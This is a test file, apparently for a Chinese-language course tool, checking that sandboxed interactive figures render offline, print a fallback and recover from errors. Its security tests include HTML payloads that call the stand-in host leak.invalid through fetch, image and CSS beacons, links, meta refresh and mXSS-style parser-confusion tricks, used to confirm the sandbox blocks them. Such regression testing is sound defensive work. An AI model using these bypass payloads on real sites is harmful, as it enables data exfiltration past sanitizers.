'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { makeCourse, newContext, open, scratch } = require('./harness');
const { readVisual, visualFigure } = require('../../../template/tools/lib/visual');

test('读者在真实课程中操作独立交互图，打印保留摘要', async () => {
  const source = scratch('visual-author');
  fs.writeFileSync(
    path.join(source, 'widget.html'),
    [
      '<!doctype html><html lang="zh-CN"><head><title>累计</title></head><body>',
      '<label>增加量 <input id="step" type="number" value="1"></label><button type="button" id="plus">累加</button>',
      '<p id="count" aria-live="polite">0</p>',
      '<script>let total=0;document.querySelector("#plus").onclick=()=>{total+=Number(document.querySelector("#step").value);document.querySelector("#count").textContent=total;};</script>',
      '</body></html>'
    ].join('\n')
  );
  fs.writeFileSync(
    path.join(source, 'visual.json'),
    JSON.stringify({
      version: 1,
      id: 'accumulate',
      title: '给累加器输入数字',
      entry: 'widget.html',
      fallback: '用读者选择的固定步长累加，连续两次加三后得到六。',
      checks: [
        {
          name: '累加一次',
          steps: [
            { action: 'input', selector: '#step', value: '3' },
            { action: 'click', selector: '#plus' },
            { action: 'text', selector: '#count', value: '3' }
          ]
        }
      ]
    })
  );
  const figure = visualFigure(readVisual(source, 'visual.json'));
  const root = makeCourse('visual-reading', { 'a.html': `<section id="probe"><h2>交互图</h2>${figure}</section>` });
  const context = await newContext({ viewport: { width: 390, height: 844 } });
  const remote = [];
  await context.route(/^https?:/, (route) => {
    remote.push(route.request().url());
    return route.abort();
  });
  const page = await open(context, root, 'a.html');
  await page.locator('#visual-accumulate.zx-visual-ready').waitFor();
  assert.equal(await page.locator('#visual-accumulate [data-visual-fallback]').isVisible(), false);
  const widget = page.frameLocator('.zx-visual-frame');
  await widget.getByLabel('增加量').fill('3');
  await widget.getByRole('button', { name: '累加' }).click();
  await widget.getByRole('button', { name: '累加' }).click();
  assert.equal(await widget.locator('#count').innerText(), '6');
  await page.emulateMedia({ media: 'print' });
  assert.equal(await page.locator('.zx-visual-frame').isVisible(), false);
  assert.equal(await page.locator('[data-visual-fallback]').isVisible(), true);
  assert.deepEqual(remote, []);
  assert.deepEqual(page.errors, []);
  await context.close();
});

test('共享库 zx:katex / zx:dagre / zx:ui 在双形态离线渲染，运行时 CSP 阻止外链，运行期报错显示重载条', async () => {
  const { gzipSync } = require('node:zlib');
  const source = scratch('visual-shared');
  fs.writeFileSync(
    path.join(source, 'math-graph.html'),
    [
      '<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">',
      '<link rel="stylesheet" href="zx:ui"><script src="zx:dagre"></script><script src="zx:katex"></script>',
      '</head><body><div class="zxv"><div id="eq"></div><div id="pos"></div>',
      '<button class="zxv-btn" id="boom" type="button">触发异常</button></div>',
      '<script>',
      'katex.render("\\\\frac{a^2+b^2}{2}", document.querySelector("#eq"));',
      'const g=new dagre.graphlib.Graph().setGraph({}).setDefaultEdgeLabel(()=>({}));',
      'g.setNode("a",{width:40,height:20});g.setNode("b",{width:40,height:20});g.setEdge("a","b");dagre.layout(g);',
      'document.querySelector("#pos").textContent=g.node("a").y < g.node("b").y ? "laid-out" : "bad";',
      'document.querySelector("#boom").onclick=()=>{setTimeout(()=>{throw new Error("boom");},0);};',
      '</script></body></html>'
    ].join('\n')
  );
  fs.writeFileSync(
    path.join(source, 'visual.json'),
    JSON.stringify({
      version: 1,
      id: 'shared-demo',
      title: '共享库离线图件',
      entry: 'math-graph.html',
      fallback: '共享 KaTeX 与 Dagre 离线渲染。',
      checks: [
        {
          name: '基本可见',
          steps: [
            { action: 'click', selector: '#eq' },
            { action: 'text', selector: '#pos', value: 'laid-out' }
          ]
        }
      ]
    })
  );
  const item = readVisual(source, 'visual.json');
  const tinySnap =
    'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==';
  const figure = visualFigure(item, { snapshot: tinySnap });
  const root = makeCourse('visual-shared-reading', {
    'a.html': `<section id="probe"><h2>共享图件</h2>${figure}</section>`
  });
  const context = await newContext({ viewport: { width: 1280, height: 800 } });
  const remote = [];
  await context.route(/^https?:/, (route) => {
    remote.push(route.request().url());
    return route.abort();
  });
  const page = await open(context, root, 'a.html');
  await page.locator('#visual-shared-demo.zx-visual-ready').waitFor();
  assert.equal(await page.locator('#visual-shared-demo .zx-visual-frame').isVisible(), true);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), false);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), false);
  const widget = page.frameLocator('#visual-shared-demo .zx-visual-frame');
  assert.equal(await widget.locator('#pos').innerText(), 'laid-out');
  assert.equal(await widget.locator('#eq .katex').count(), 1);
  // Guardrail 3: KaTeX @font-face inside srcdoc MUST be embedded data: URIs (no broken relative fonts/).
  const hasInlineFont = await widget.locator('body').evaluate(() => {
    const styles = [...document.querySelectorAll('style')].map((s) => s.textContent).join('');
    return styles.includes('data:font/woff2;base64,') && !/url\(['"]?fonts\//.test(styles);
  });
  assert.equal(hasInlineFont, true, 'zx:katex 字体必须在目录版与单文件版均以 data: URI 内联');

  // V-04: post-ready runtime error shows reload bar instead of deleting iframe.
  await widget.locator('#boom').click();
  await page.locator('#visual-shared-demo .zx-visual-notice').waitFor();
  assert.equal(await page.locator('#visual-shared-demo .zx-visual-frame').count(), 1);
  await page.locator('#visual-shared-demo .zx-visual-reload').click();
  await page.locator('#visual-shared-demo .zx-visual-notice').waitFor({ state: 'hidden' });
  await page.locator('#visual-shared-demo.zx-visual-ready').waitFor();
  assert.equal(await page.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), false);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), false);

  // Ready figure: print hides iframe and restores snapshot + fallback; returning to screen re-hides both.
  await page.emulateMedia({ media: 'print' });
  assert.equal(await page.locator('#visual-shared-demo.zx-visual-ready').count(), 1);
  assert.equal(await page.locator('#visual-shared-demo .zx-visual-frame').isVisible(), false);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), true);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), true);
  await page.emulateMedia({ media: 'screen' });
  assert.equal(await page.locator('#visual-shared-demo .zx-visual-frame').isVisible(), true);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), false);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), false);

  // V-01 defense-in-depth: tampered payload missing CSP meta is still strictly inspected; external JS navigation & fetch are blocked by host frame-src 'none' + iframe CSP.
  const navProbe = gzipSync(
    [
      '<!doctype html><html><head><title>nav</title></head><body>',
      '<p id="state">ready</p>',
      '<button id="go-link" type="button">link</button>',
      '<button id="go-js" type="button">js</button>',
      '<script>',
      'fetch("https://leak.invalid/api").catch(()=>{});',
      'document.querySelector("#go-link").onclick=()=>{const a=document.createElement("a");a.href="https://leak.invalid/link";document.body.append(a);a.click();document.querySelector("#state").textContent="clicked-link";};',
      'document.querySelector("#go-js").onclick=()=>{location.href="https://leak.invalid/js";};',
      '</script></body></html>'
    ].join('')
  ).toString('base64');
  await widget.locator('#boom').click();
  await page.locator('#visual-shared-demo .zx-visual-notice').waitFor();
  await page.evaluate((payload) => {
    const fig = document.querySelector('#visual-shared-demo');
    fig.dataset.zxVisual = payload;
    fig.removeAttribute('data-visual-libs');
  }, navProbe);
  await page.locator('#visual-shared-demo .zx-visual-reload').click();
  await page.locator('#visual-shared-demo .zx-visual-frame').waitFor();
  const injectedCsp = await page.locator('#visual-shared-demo .zx-visual-frame').getAttribute('srcdoc');
  assert.match(injectedCsp || '', /http-equiv="Content-Security-Policy"[^>]*default-src 'none'/);
  const probeFrame = page.frameLocator('#visual-shared-demo .zx-visual-frame');
  await probeFrame.locator('#go-link').click();
  await page.waitForTimeout(200);
  // Reload a fresh iframe to verify JS location.href self-navigation is also blocked by host frame-src 'none'.
  const navJsPage = await open(context, root, 'a.html');
  await navJsPage.locator('#visual-shared-demo.zx-visual-ready').waitFor();
  assert.equal(await navJsPage.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), false);
  assert.equal(await navJsPage.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), false);
  await navJsPage.frameLocator('#visual-shared-demo .zx-visual-frame').locator('#boom').click();
  await navJsPage.locator('#visual-shared-demo .zx-visual-notice').waitFor();
  await navJsPage.evaluate((payload) => {
    const fig = document.querySelector('#visual-shared-demo');
    fig.dataset.zxVisual = payload;
    fig.removeAttribute('data-visual-libs');
  }, navProbe);
  await navJsPage.locator('#visual-shared-demo .zx-visual-reload').click();
  await navJsPage.locator('#visual-shared-demo .zx-visual-frame').waitFor();
  await navJsPage.frameLocator('#visual-shared-demo .zx-visual-frame').locator('#go-js').click();
  await navJsPage.waitForTimeout(250);
  await navJsPage.close();

  // V-01 runtime DOMParser bypass regressions (aligned with static validateVisualHtml; bypasses zx check by tampering DOM after load in both folder & packed modes).
  const runtimeBypasses = [
    {
      reject: true,
      html: '<!doctype html><html><head><title>img</title></head><body><img src="https://leak.invalid/ping.png"></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head><style>body{background:url(https://leak.invalid/bg.png)}</style></head><body></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head></head><body><img srcset="https://leak.invalid/x.png 2x"></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head></head><body><img imagesrcset="https://leak.invalid/x.png 2x" imagesizes="100vw"></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head><script data-zx-lib="katex"></script></head><body></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head></head><body><a href="https://leak.invalid/out">out</a></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head><script type="module">console.log(1)</script></head><body></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><template><head></head></template><head></head><body><script>fetch("https://leak.invalid/t").catch(()=>{});</script></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><noscript><head></head></noscript><head></head><body><script>fetch("https://leak.invalid/n").catch(()=>{});</script></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><!-- a --!><head></head><body><script>fetch("https://leak.invalid/b").catch(()=>{});</script><!-- b --><head></head><body></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><!--><head></head><body><script>fetch("https://leak.invalid/c").catch(()=>{});</script><!-- --><head></head><body></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head></head><body><xmp><!--</xmp><form><math><mtext></form><form><mglyph><style></math><meta http-equiv="refresh" content="0;url=https://leak.invalid/mxss"></style></mglyph></form></mtext></math></form><xmp>--></xmp></body></html>'
    },
    {
      reject: true,
      html: '<!doctype html><html><head></head><body><svg><script href="https://leak.invalid/s.js"></script></svg></body></html>'
    },
    {
      reject: false,
      html: '<!doctype html><html data-x="<head>"><head></head><body><script>fetch("https://leak.invalid/a").catch(()=>{});</script></body></html>'
    }
  ];
  for (const itemCase of runtimeBypasses) {
    const bp = await open(context, root, 'a.html');
    await bp.locator('#visual-shared-demo.zx-visual-ready').waitFor();
    await bp.frameLocator('#visual-shared-demo .zx-visual-frame').locator('#boom').click();
    await bp.locator('#visual-shared-demo .zx-visual-notice').waitFor();
    const encoded = gzipSync(itemCase.html).toString('base64');
    await bp.evaluate((payload) => {
      const fig = document.querySelector('#visual-shared-demo');
      fig.dataset.zxVisual = payload;
      fig.removeAttribute('data-visual-libs');
    }, encoded);
    await bp.locator('#visual-shared-demo .zx-visual-reload').click();
    await bp.waitForTimeout(200);
    if (itemCase.reject) {
      assert.equal(await bp.locator('#visual-shared-demo .zx-visual-frame').count(), 0);
      assert.equal(await bp.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), true);
      assert.equal(await bp.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), true);
    } else {
      const srcdoc = await bp.locator('#visual-shared-demo .zx-visual-frame').getAttribute('srcdoc');
      assert.match(srcdoc || '', /<head>\s*<meta http-equiv="Content-Security-Policy"[^>]*default-src 'none'/i);
    }
    await bp.close();
  }
  assert.deepEqual(remote, [], '运行时 DOMParser + 严格 CSP 必须拦截一切外链与绕过载荷');

  // Unready figure (no zx-visual-ready after navProbe reload): print still hides iframe and keeps snapshot + fallback visible.
  await page.emulateMedia({ media: 'print' });
  assert.equal(await page.locator('#visual-shared-demo .zx-visual-frame').isVisible(), false);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-snapshot]').isVisible(), true);
  assert.equal(await page.locator('#visual-shared-demo [data-visual-fallback]').isVisible(), true);
  await context.close();
});
